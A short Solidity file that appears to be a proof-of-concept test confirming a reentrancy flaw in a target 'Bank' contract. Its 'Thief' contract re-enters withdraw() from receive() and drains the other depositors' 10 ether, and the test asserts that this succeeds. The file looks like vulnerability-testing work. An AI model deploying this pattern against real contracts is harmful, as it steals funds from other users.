// SPDX-License-Identifier: Apache-2.0
// Proves: reentrancy-eth
pragma solidity 0.8.35;
import {Bank} from "../src/Target.sol";

contract Thief {
    Bank immutable bank;
    constructor(Bank b) { bank = b; }
    function rob() external payable { bank.deposit{value: msg.value}(); bank.withdraw(); }
    receive() external payable { if (address(bank).balance >= msg.value) bank.withdraw(); }
}

contract Proof {
    function test_thief_takes_other_peoples_money() external {
        Bank bank = new Bank();
        bank.deposit{value: 10 ether}();
        Thief thief = new Thief(bank);
        thief.rob{value: 1 ether}();
        require(address(thief).balance == 11 ether && address(bank).balance == 0, "bank is safe");
    }
}
